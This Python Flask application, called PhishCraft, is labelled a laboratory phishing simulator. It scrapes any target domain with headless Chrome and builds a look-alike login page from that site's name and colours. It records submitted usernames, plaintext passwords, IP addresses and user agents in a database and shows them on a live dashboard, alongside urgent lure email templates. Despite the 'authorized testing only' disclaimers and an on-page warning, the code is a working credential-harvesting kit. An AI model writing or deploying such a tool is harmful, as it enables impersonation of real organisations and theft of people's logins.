#!/usr/bin/env python3
"""
PhishCraft - Adaptive Phishing Simulator with Contextual Payloads
A proof-of-concept for generating contextual phishing content based on target organization fingerprinting.
This is a safe laboratory simulation and should not be used for actual phishing activities.
"""
import os
import re
import sys
import json
import time
import base64
import hashlib
import sqlite3
import argparse
import requests
import subprocess
from datetime import datetime
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
from flask import Flask, render_template_string, request, jsonify, redirect, url_for
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
import threading
import random
import string
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import smtplib
import socket

# Initialize Flask app
app = Flask(__name__)

# Database setup
DB_NAME = "phishcraft.db"

def init_db():
    """Initialize the SQLite database with required tables."""
    conn = sqlite3.connect(DB_NAME)
    cursor = conn.cursor()
    
    # Create tables
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS targets (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            domain TEXT UNIQUE NOT NULL,
            fingerprint TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS phishing_pages (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            target_id INTEGER,
            template_name TEXT,
            content TEXT,
            url_path TEXT UNIQUE,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            FOREIGN KEY (target_id) REFERENCES targets (id)
        )
    ''')
    
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS captured_credentials (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            page_id INTEGER,
            username TEXT,
            password TEXT,
            ip_address TEXT,
            user_agent TEXT,
            captured_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            FOREIGN KEY (page_id) REFERENCES phishing_pages (id)
        )
    ''')
    
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS email_templates (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT,
            subject TEXT,
            body TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    
    # Insert default email templates
    default_templates = [
        ("Generic Login", "Urgent: Account Verification Required", "Dear user, your account requires immediate verification. Please click the link below to verify your credentials: [PHISHING_LINK]"),
        ("Service Update", "Important Security Update", "We've detected suspicious activity on your account. Please log in immediately to secure your account: [PHISHING_LINK]"),
        ("Password Reset", "Password Reset Request", "A password reset request was made for your account. If this wasn't you, please verify your account now: [PHISHING_LINK]")
    ]
    
    cursor.executemany('''
        INSERT OR IGNORE INTO email_templates (name, subject, body)
        VALUES (?, ?, ?)
    ''', default_templates)
    
    conn.commit()
    conn.close()

def fingerprint_site(domain):
    """
    Fingerprint a target site to extract organizational information.
    Returns a dictionary with site characteristics.
    """
    chrome_options = Options()
    chrome_options.add_argument("--headless")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--disable-gpu")
    chrome_options.add_argument("--window-size=1920,1080")
    
    try:
        driver = webdriver.Chrome(options=chrome_options)
        driver.get(f"https://{domain}")
        
        # Wait for page to load
        WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.TAG_NAME, "body"))
        )
        
        # Extract relevant information
        title = driver.title
        soup = BeautifulSoup(driver.page_source, 'html.parser')
        
        # Extract text content
        text_content = soup.get_text()
        meta_desc = soup.find("meta", attrs={"name": "description"})
        description = meta_desc.get("content") if meta_desc else ""
        
        # Extract color schemes (simplified)
        style_tags = soup.find_all("style")
        color_info = []
        for style in style_tags:
            if style.string:
                # Find color definitions in CSS
                colors = re.findall(r'#[0-9a-fA-F]{3,6}|rgb\([^)]+\)', style.string)
                color_info.extend(colors)
        
        # Extract company name from title or meta
        company_name = ""
        if " - " in title:
            parts = title.split(" - ")
            company_name = parts[-1].strip()
        elif "|" in title:
            parts = title.split("|")
            company_name = parts[-1].strip()
        
        # Extract common organizational keywords
        org_keywords = [
            "login", "sign in", "portal", "dashboard", "account", "profile",
            "admin", "staff", "employee", "customer", "client", "member"
        ]
        
        found_keywords = []
        for keyword in org_keywords:
            if keyword.lower() in text_content.lower():
                found_keywords.append(keyword)
        
        # Extract images (logos, etc.)
        img_tags = soup.find_all("img")
        logo_urls = []
        for img in img_tags:
            src = img.get("src", "")
            if any(keyword in src.lower() for keyword in ["logo", "brand", "icon"]):
                logo_urls.append(urljoin(f"https://{domain}", src))
        
        fingerprint = {
            "domain": domain,
            "title": title,
            "description": description,
            "company_name": company_name,
            "keywords": found_keywords,
            "colors": list(set(color_info))[:5],  # Limit to first 5 unique colors
            "logo_urls": logo_urls,
            "text_sample": text_content[:500]  # First 500 characters
        }
        
        driver.quit()
        return fingerprint
        
    except Exception as e:
        print(f"Error fingerprinting {domain}: {str(e)}")
        return None

def generate_phishing_content(fingerprint, template_type="login"):
    """
    Generate phishing page content based on site fingerprint.
    """
    company_name = fingerprint.get("company_name", "Target Organization")
    title = fingerprint.get("title", "Login Portal")
    colors = fingerprint.get("colors", ["#333333", "#007bff"])
    
    if template_type == "login":
        html_template = f"""
        <!DOCTYPE html>
        <html lang="en">
        <head>
            <meta charset="UTF-8">
            <meta name="viewport" content="width=device-width, initial-scale=1.0">
            <title>{title}</title>
            <style>
                body {{
                    font-family: Arial, sans-serif;
                    background-color: #f5f5f5;
                    margin: 0;
                    padding: 0;
                    display: flex;
                    justify-content: center;
                    align-items: center;
                    height: 100vh;
                }}
                .login-container {{
                    background-color: white;
                    padding: 30px;
                    border-radius: 8px;
                    box-shadow: 0 4px 12px rgba(0,0,0,0.1);
                    width: 100%;
                    max-width: 400px;
                }}
                .logo {{
                    text-align: center;
                    margin-bottom: 20px;
                }}
                .logo h1 {{
                    color: {colors[0] if colors else '#333'};
                    margin: 0;
                    font-size: 24px;
                }}
                .form-group {{
                    margin-bottom: 15px;
                }}
                .form-group label {{
                    display: block;
                    margin-bottom: 5px;
                    color: #333;
                }}
                .form-group input {{
                    width: 100%;
                    padding: 10px;
                    border: 1px solid #ddd;
                    border-radius: 4px;
                    box-sizing: border-box;
                }}
                .btn {{
                    width: 100%;
                    padding: 12px;
                    background-color: {colors[1] if len(colors) > 1 else '#007bff'};
                    color: white;
                    border: none;
                    border-radius: 4px;
                    cursor: pointer;
                    font-size: 16px;
                }}
                .btn:hover {{
                    background-color: {colors[1] if len(colors) > 1 else '#007bff'};
                    opacity: 0.9;
                }}
                .warning {{
                    color: #dc3545;
                    font-size: 14px;
                    margin-top: 10px;
                    text-align: center;
                }}
            </style>
        </head>
        <body>
            <div class="login-container">
                <div class="logo">
                    <h1>{company_name} Portal</h1>
                </div>
                <form id="loginForm" method="POST" action="/capture">
                    <input type="hidden" name="page_id" value="{{{{page_id}}}}">
                    <div class="form-group">
                        <label for="username">Username or Email</label>
                        <input type="text" id="username" name="username" required>
                    </div>
                    <div class="form-group">
                        <label for="password">Password</label>
                        <input type="password" id="password" name="password" required>
                    </div>
                    <button type="submit" class="btn">Sign In</button>
                </form>
                <div class="warning">
                    This is a security test. Do not enter real credentials.
                </div>
            </div>
        </body>
        </html>
        """
    else:
        # Default template
        html_template = f"<h1>{company_name} Phishing Page</h1><p>This is a simulated phishing page for testing purposes.</p>"
    
    return html_template

def save_target_fingerprint(domain, fingerprint):
    """Save target fingerprint to database."""
    conn = sqlite3.connect(DB_NAME)
    cursor = conn.cursor()
    
    # Insert or update target
    cursor.execute('''
        INSERT OR REPLACE INTO targets (domain, fingerprint)
        VALUES (?, ?)
    ''', (domain, json.dumps(fingerprint)))
    
    target_id = cursor.lastrowid
    if not target_id:
        cursor.execute('SELECT id FROM targets WHERE domain = ?', (domain,))
        target_id = cursor.fetchone()[0]
    
    # Generate phishing page
    content = generate_phishing_content(fingerprint)
    
    # Generate unique URL path
    url_path = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
    
    cursor.execute('''
        INSERT INTO phishing_pages (target_id, template_name, content, url_path)
        VALUES (?, ?, ?, ?)
    ''', (target_id, "generated", content, url_path))
    
    conn.commit()
    conn.close()
    
    return url_path

def get_client_ip():
    """Get client IP address."""
    if request.headers.getlist("X-Forwarded-For"):
        ip = request.headers.getlist("X-Forwarded-For")[0].split(',')[0]
    else:
        ip = request.remote_addr
    return ip

@app.route('/')
def index():
    """Main dashboard."""
    return render_template_string('''
    <!DOCTYPE html>
    <html>
    <head>
        <title>PhishCraft Dashboard</title>
        <style>
            body { font-family: Arial, sans-serif; margin: 40px; }
            .container { max-width: 800px; margin: 0 auto; }
            .card { border: 1px solid #ddd; padding: 20px; margin: 10px 0; border-radius: 5px; }
            input, button { padding: 10px; margin: 5px; }
            .status { padding: 10px; margin: 10px 0; border-radius: 5px; }
            .success { background-color: #d4edda; color: #155724; }
            .error { background-color: #f8d7da; color: #721c24; }
        </style>
    </head>
    <body>
        <div class="container">
            <h1>PhishCraft - Phishing Simulator</h1>
            <p><strong>WARNING: This is a simulation tool for authorized security testing only.</strong></p>
            
            <div class="card">
                <h2>Fingerprint Target Site</h2>
                <form id="fingerprintForm">
                    <input type="text" id="domain" placeholder="Enter target domain (e.g., example.com)" style="width: 300px;">
                    <button type="submit">Fingerprint</button>
                </form>
                <div id="fingerprintStatus"></div>
            </div>
            
            <div class="card">
                <h2>Generated Phishing Pages</h2>
                <div id="phishingPages"></div>
            </div>
            
            <div class="card">
                <h2>Captured Credentials</h2>
                <div id="credentials"></div>
            </div>
        </div>
        
        <script>
            document.getElementById('fingerprintForm').onsubmit = function(e) {
                e.preventDefault();
                const domain = document.getElementById('domain').value;
                const statusDiv = document.getElementById('fingerprintStatus');
                
                statusDiv.innerHTML = '<div class="status">Fingerprinting in progress...</div>';
                
                fetch('/api/fingerprint', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({domain: domain})
                })
                .then(response => response.json())
                .then(data => {
                    if (data.success) {
                        statusDiv.innerHTML = '<div class="status success">Fingerprinting complete! Phishing page available at: /p/' + data.url_path + '</div>';
                        loadPhishingPages();
                    } else {
                        statusDiv.innerHTML = '<div class="status error">Error: ' + data.error + '</div>';
                    }
                })
                .catch(error => {
                    statusDiv.innerHTML = '<div class="status error">Error: ' + error + '</div>';
                });
            };
            
            function loadPhishingPages() {
                fetch('/api/phishing_pages')
                .then(response => response.json())
                .then(data => {
                    const pagesDiv = document.getElementById('phishingPages');
                    pagesDiv.innerHTML = '';
                    data.pages.forEach(page => {
                        pagesDiv.innerHTML += '<p><a href="/p/' + page.url_path + '" target="_blank">/' + page.url_path + '</a> - ' + page.domain + '</p>';
                    });
                });
            }
            
            function loadCredentials() {
                fetch('/api/credentials')
                .then(response => response.json())
                .then(data => {
                    const credsDiv = document.getElementById('credentials');
                    credsDiv.innerHTML = '';
                    data.credentials.forEach(cred => {
                        credsDiv.innerHTML += '<p><strong>Page:</strong> ' + cred.url_path + ' <strong>User:</strong> ' + cred.username + ' <strong>IP:</strong> ' + cred.ip_address + ' <strong>Time:</strong> ' + cred.captured_at + '</p>';
                    });
                });
            }
            
            // Load initial data
            loadPhishingPages();
            loadCredentials();
            
            // Refresh every 10 seconds
            setInterval(function() {
                loadPhishingPages();
                loadCredentials();
            }, 10000);
        </script>
    </body>
    </html>
    ''')

@app.route('/api/fingerprint', methods=['POST'])
def api_fingerprint():
    """API endpoint for fingerprinting a domain."""
    try:
        data = request.json
        domain = data.get('domain')
        
        if not domain:
            return jsonify({"success": False, "error": "No domain provided"})
        
        # Validate domain format
        if not re.match(r'^[a-zA-Z0-9][a-zA-Z0-9-]{1,61}[a-zA-Z0-9](\.[a-zA-Z0-9][a-zA-Z0-9-]{1,61}[a-zA-Z0-9})*$', domain):
            return jsonify({"success": False, "error": "Invalid domain format"})
        
        fingerprint = fingerprint_site(domain)
        if not fingerprint:
            return jsonify({"success": False, "error": "Could not fingerprint domain"})
        
        url_path = save_target_fingerprint(domain, fingerprint)
        
        return jsonify({
            "success": True,
            "domain": domain,
            "url_path": url_path,
            "fingerprint": fingerprint
        })
        
    except Exception as e:
        return jsonify({"success": False, "error": str(e)})

@app.route('/api/phishing_pages')
def api_phishing_pages():
    """API endpoint to get phishing pages."""
    conn = sqlite3.connect(DB_NAME)
    cursor = conn.cursor()
    
    cursor.execute('''
        SELECT pp.url_path, t.domain
        FROM phishing_pages pp
        JOIN targets t ON pp.target_id = t.id
    ''')
    
    pages = [{"url_path": row[0], "domain": row[1]} for row in cursor.fetchall()]
    conn.close()
    
    return jsonify({"pages": pages})

@app.route('/api/credentials')
def api_credentials():
    """API endpoint to get captured credentials."""
    conn = sqlite3.connect(DB_NAME)
    cursor = conn.cursor()
    
    cursor.execute('''
        SELECT cc.username, cc.password, cc.ip_address, cc.captured_at, pp.url_path
        FROM captured_credentials cc
        JOIN phishing_pages pp ON cc.page_id = pp.id
        ORDER BY cc.captured_at DESC
        LIMIT 50
    ''')
    
    credentials = []
    for row in cursor.fetchall():
        credentials.append({
            "username": row[0],
            "password": row[1],
            "ip_address": row[2],
            "captured_at": row[3],
            "url_path": row[4]
        })
    
    conn.close()
    return jsonify({"credentials": credentials})

@app.route('/p/<path:url_path>')
def phishing_page(url_path):
    """Serve a phishing page."""
    conn = sqlite3.connect(DB_NAME)
    cursor = conn.cursor()
    
    cursor.execute('''
        SELECT content, id FROM phishing_pages WHERE url_path = ?
    ''', (url_path,))
    
    result = cursor.fetchone()
    conn.close()
    
    if not result:
        return "Page not found", 404
    
    content, page_id = result
    
    # Replace placeholder with actual page ID
    content = content.replace("{{page_id}}", str(page_id))
    
    return content

@app.route('/capture', methods=['POST'])
def capture_credentials():
    """Capture credentials from phishing page."""
    username = request.form.get('username')
    password = request.form.get('password')
    page_id = request.form.get('page_id')
    
    if not all([username, password, page_id]):
        return "Missing credentials", 400
    
    conn = sqlite3.connect(DB_NAME)
    cursor = conn.cursor()
    
    cursor.execute('''
        INSERT INTO captured_credentials (page_id, username, password, ip_address, user_agent)
        VALUES (?, ?, ?, ?, ?)
    ''', (
        page_id,
        username,
        password,
        get_client_ip(),
        request.headers.get('User-Agent', '')
    ))
    
    conn.commit()
    conn.close()
    
    # Redirect to a "success" page or original site
    return '''
    <html>
    <head><title>Verification Successful</title></head>
    <body>
        <h1>Verification Successful</h1>
        <p>Your account has been verified successfully.</p>
        <p><strong>THIS IS A SIMULATION - NO REAL ACCOUNT WAS VERIFIED</strong></p>
    </body>
    </html>
    '''

def create_demo_org():
    """Create a demo organization for testing."""
    # This would typically involve setting up a test website
    # For this PoC, we'll just return a sample domain
    return "demo.example.com"

def main():
    """Main function to run the PhishCraft application."""
    parser = argparse.ArgumentParser(description='PhishCraft - Adaptive Phishing Simulator')
    parser.add_argument('--port', type=int, default=5000, help='Port to run the server on')
    parser.add_argument('--demo', action='store_true', help='Run with demo organization')
    args = parser.parse_args()
    
    # Initialize database
    init_db()
    
    # Create demo if requested
    if args.demo:
        print("Setting up demo organization...")
        demo_domain = create_demo_org()
        print(f"Demo domain: {demo_domain}")
        
        # Fingerprint the demo site
        fingerprint = {
            "domain": demo_domain,
            "title": "DemoCorp Portal",
            "description": "Employee portal for DemoCorp",
            "company_name": "DemoCorp",
            "keywords": ["login", "employee", "portal"],
            "colors": ["#2c3e50", "#3498db"],
            "logo_urls": [],
            "text_sample": "Welcome to DemoCorp employee portal. Sign in to access your account."
        }
        
        url_path = save_target_fingerprint(demo_domain, fingerprint)
        print(f"Phishing page created at: /p/{url_path}")
    
    print(f"Starting PhishCraft server on port {args.port}...")
    print("Access the dashboard at: http://localhost:{}".format(args.port))
    print("WARNING: This is a simulation tool for authorized security testing only.")
    
    app.run(host='0.0.0.0', port=args.port, debug=False)

if __name__ == '__main__':
    main()
